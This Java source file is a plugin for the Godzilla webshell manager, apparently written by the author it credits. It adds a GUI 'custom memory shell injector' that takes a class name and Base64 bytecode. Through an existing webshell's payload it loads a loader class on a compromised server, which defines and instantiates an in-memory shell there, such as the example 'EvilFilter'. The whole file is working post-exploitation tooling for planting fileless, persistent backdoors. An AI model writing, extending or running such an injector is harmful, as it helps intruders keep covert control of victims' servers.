package shells.plugins.java;

import core.Encoding;
import core.annotation.PluginAnnotation;
import core.imp.Payload;
import core.imp.Plugin;
import core.shell.ShellEntity;
import core.ui.component.RTextArea;
import core.ui.component.dialog.GOptionPane;
import shells.payloads.java.JavaShell;
import util.Log;
import util.automaticBindClick;
import util.functions;
import util.http.ReqParameter;

import javax.swing.*;
import java.awt.*;
import java.awt.event.ComponentAdapter;
import java.awt.event.ComponentEvent;
import java.io.InputStream;
import java.lang.reflect.Method;

/**
 * 自定义内存马注入插件
 * 支持通过Base64编码的字节码和类名，使用defineClass方式加载内存马
 */
@PluginAnnotation(payloadName = "JavaDynamicPayload", Name = "CustomMemShellInjector", DisplayName = "自定义内存马注入器")
public class CustomMemShellInjector implements Plugin {
    private final JPanel panel = new JPanel(new BorderLayout());

    // GUI组件
    private final JLabel classNameLabel = new JLabel("类名: ");
    private final JTextField classNameTextField = new JTextField(30);
    private final JLabel base64CodeLabel = new JLabel("Base64编码的字节码: ");
    private final JTextArea base64CodeTextArea = new JTextArea(10, 50);
    private final JScrollPane base64CodeScrollPane = new JScrollPane(base64CodeTextArea);
    private final JButton injectButton = new JButton("注入");
    private final JSplitPane splitPane = new JSplitPane();
    private final RTextArea resultTextArea = new RTextArea();

    // Godzilla相关
    private ShellEntity shellEntity;
    private Payload payload;
    private Encoding encoding;

    // 加载器类名
    private static final String LOADER_CLASS_NAME = "CustomMemShellLoader";

    public CustomMemShellInjector() {
        // 初始化结果区域
        this.resultTextArea.append("自定义内存马注入器 CustomMemShellInjector v1.0\n");
        this.resultTextArea.append("Author：kagty1\n");
        this.resultTextArea.append("博客地址：https://kagty1.github.io/\n");
        this.resultTextArea.append("使用说明：\n");
        this.resultTextArea.append("1. 输入内存马类的完整类名（例如：com.example.EvilFilter）\n");
        this.resultTextArea.append("2. 输入内存马类字节码的Base64编码\n");
        this.resultTextArea.append("3. 点击\"注入\"按钮执行加载\n");
        this.resultTextArea.append("4. 加载器将使用ClassLoader.defineClass()方法加载类并实例化\n\n");

        // 设置Base64编码文本区域
        this.base64CodeTextArea.setLineWrap(true);
        this.base64CodeTextArea.setWrapStyleWord(true);
        this.base64CodeTextArea.setFont(new Font(Font.MONOSPACED, Font.PLAIN, 12));

        // 设置分割面板
        this.splitPane.setOrientation(JSplitPane.VERTICAL_SPLIT);
        this.splitPane.setDividerSize(5);

        // 创建顶部面板（输入区域）
        JPanel topPanel = new JPanel(new BorderLayout());
        JPanel inputPanel = new JPanel(new GridBagLayout());
        GridBagConstraints gbc = new GridBagConstraints();
        gbc.insets = new Insets(5, 5, 5, 5);
        gbc.anchor = GridBagConstraints.WEST;

        // 类名输入
        gbc.gridx = 0;
        gbc.gridy = 0;
        inputPanel.add(classNameLabel, gbc);
        gbc.gridx = 1;
        gbc.fill = GridBagConstraints.HORIZONTAL;
        gbc.weightx = 1.0;
        inputPanel.add(classNameTextField, gbc);

        // Base64编码输入
        gbc.gridx = 0;
        gbc.gridy = 1;
        gbc.fill = GridBagConstraints.NONE;
        gbc.weightx = 0;
        gbc.anchor = GridBagConstraints.NORTHWEST;
        inputPanel.add(base64CodeLabel, gbc);
        gbc.gridx = 1;
        gbc.fill = GridBagConstraints.BOTH;
        gbc.weightx = 1.0;
        gbc.weighty = 1.0;
        inputPanel.add(base64CodeScrollPane, gbc);

        // 按钮面板
        JPanel buttonPanel = new JPanel();
        buttonPanel.add(injectButton);

        topPanel.add(inputPanel, BorderLayout.CENTER);
        topPanel.add(buttonPanel, BorderLayout.SOUTH);

        // 设置分割面板的组件
        this.splitPane.setTopComponent(topPanel);
        this.splitPane.setBottomComponent(new JScrollPane(this.resultTextArea));

        // 添加分割面板大小调整监听器
        this.splitPane.addComponentListener(new ComponentAdapter() {
            public void componentResized(ComponentEvent e) {
                CustomMemShellInjector.this.splitPane.setDividerLocation(0.6);
            }
        });

        // 将分割面板添加到主面板
        this.panel.add(this.splitPane);
    }

    private void injectButtonClick(java.awt.event.ActionEvent actionEvent) {
        try {
            // 获取用户输入
            String className = this.classNameTextField.getText().trim();
            String base64Code = this.base64CodeTextArea.getText().trim();

            // 参数验证，是否为空
            if (className.isEmpty()) {
                GOptionPane.showMessageDialog(this.panel, "类名不能为空", "错误", 2);
                return;
            }

            if (base64Code.isEmpty()) {
                GOptionPane.showMessageDialog(this.panel, "Base64编码的字节码不能为空", "错误", 2);
                return;
            }

            // 记录开始时间
            long startTime = System.currentTimeMillis();
            this.resultTextArea.append(String.format("\n[%s] 开始注入内存马...\n",
                    new java.text.SimpleDateFormat("HH:mm:ss").format(new java.util.Date())));
            this.resultTextArea.append(String.format("类名: %s\n", className));
            this.resultTextArea.append(String.format("Base64编码长度: %d 字符\n", base64Code.length()));

            byte[] loaderBytes = null;

            // 方式1: 从资源文件加载（jar包根目录，因为类在根包中）
            InputStream loaderStream = this.getClass().getResourceAsStream("/CustomMemShellLoader.class");
            if (loaderStream != null) {
                loaderBytes = functions.readInputStream(loaderStream);
                loaderStream.close();
                this.resultTextArea.append("✓ 从资源文件加载CustomMemShellLoader.class\n");
            }

            // 方式2: 从classpath加载
            if (loaderBytes == null || loaderBytes.length == 0) {
                try {
                    InputStream is = Thread.currentThread()
                            .getContextClassLoader()
                            .getResourceAsStream("CustomMemShellLoader.class");
                    if (is != null) {
                        loaderBytes = functions.readInputStream(is);
                        is.close();
                        this.resultTextArea.append("✓ 从classpath加载CustomMemShellLoader.class\n");
                    }
                } catch (Exception e) {
                    // 忽略错误，继续尝试其他方式
                }
            }

            // 方式3: 从当前类的classloader加载（如果CustomMemShellLoader在同一个jar中）
            if (loaderBytes == null || loaderBytes.length == 0) {
                try {
                    // 尝试从插件包的classloader加载
                    Class<?> loaderClass = Class.forName("CustomMemShellLoader", false,
                            this.getClass().getClassLoader());
                    InputStream is = loaderClass.getResourceAsStream("CustomMemShellLoader.class");
                    if (is != null) {
                        loaderBytes = functions.readInputStream(is);
                        is.close();
                        this.resultTextArea.append("✓ 从插件classloader加载CustomMemShellLoader.class\n");
                    }
                } catch (Exception e) {
                    // 忽略错误
                }
            }

            if (loaderBytes == null || loaderBytes.length == 0) {
                GOptionPane.showMessageDialog(this.panel,
                        "无法加载CustomMemShellLoader类，请确保类文件已编译并存在于classpath中", "错误", 2);
                return;
            }

            this.resultTextArea.append(String.format("正在加载类: %s\n", LOADER_CLASS_NAME));

            Class javaShell = JavaShell.class;
            Method ducn = getMethod(javaShell, "dynamicUpdateClassName", String.class, byte[].class);
            byte[] bincode = (byte[]) ducn.invoke(this.payload, LOADER_CLASS_NAME, loaderBytes);

            ReqParameter parameter0 = new ReqParameter();
            parameter0.add("binCode", bincode);
            parameter0.add("codeName", LOADER_CLASS_NAME);

            byte[] result0 = this.payload.evalFunc((String)null, "include", parameter0);
            String resultString0 = (new String(result0)).trim();
            this.resultTextArea.append(String.format("CustomMemShellLoader加载:\n%s\n", resultString0));


            ReqParameter reqParameter = new ReqParameter();
            reqParameter.add("base64Code", base64Code);
            reqParameter.add("className", className);
            reqParameter.add("evalClassName", LOADER_CLASS_NAME);



            this.resultTextArea.append("正在执行defineClass...\n");

            byte[] result = this.payload.evalFunc(null, "run", reqParameter);


            String resultString = this.encoding.Decoding(result);
            long endTime = System.currentTimeMillis();
            long duration = endTime - startTime;

            this.resultTextArea.append(String.format("执行耗时: %d 毫秒\n", duration));
            this.resultTextArea.append(String.format("注入完成，请尝试连接内存马"));

            GOptionPane.showMessageDialog(this.panel, "注入成功！", "提示", 1);

            Log.log(resultString, new Object[0]);

        } catch (Exception e) {
            String errorMsg = "注入过程中发生异常: " + e.getMessage();
            Log.error(e);
            this.resultTextArea.append(String.format("错误: %s\n", errorMsg));
            GOptionPane.showMessageDialog(this.panel, errorMsg, "错误", 2);
        }
    }

    /**
     * 初始化插件
     */
    @Override
    public void init(ShellEntity shellEntity) {
        this.shellEntity = shellEntity;
        this.payload = this.shellEntity.getPayloadModule();
        this.encoding = Encoding.getEncoding(this.shellEntity);
        // 绑定按钮点击事件（自动绑定方法名 + "Click"的方法）
        automaticBindClick.bindJButtonClick(this, this);
    }

    /**
     * 返回插件视图面板
     */
    @Override
    public JPanel getView() {
        return this.panel;
    }


    // 获取指定类的指定方法
    public static Method getMethod(Class clazz, String methodName, Class<?>...
            params) throws Exception {
        Method method = null;
        while (clazz != null){
            try {
                method = clazz.getDeclaredMethod(methodName,params);
                method.setAccessible(true);
                break;
            }catch (NoSuchMethodException e){
                clazz = clazz.getSuperclass();
            } }
        return method;
    }
}

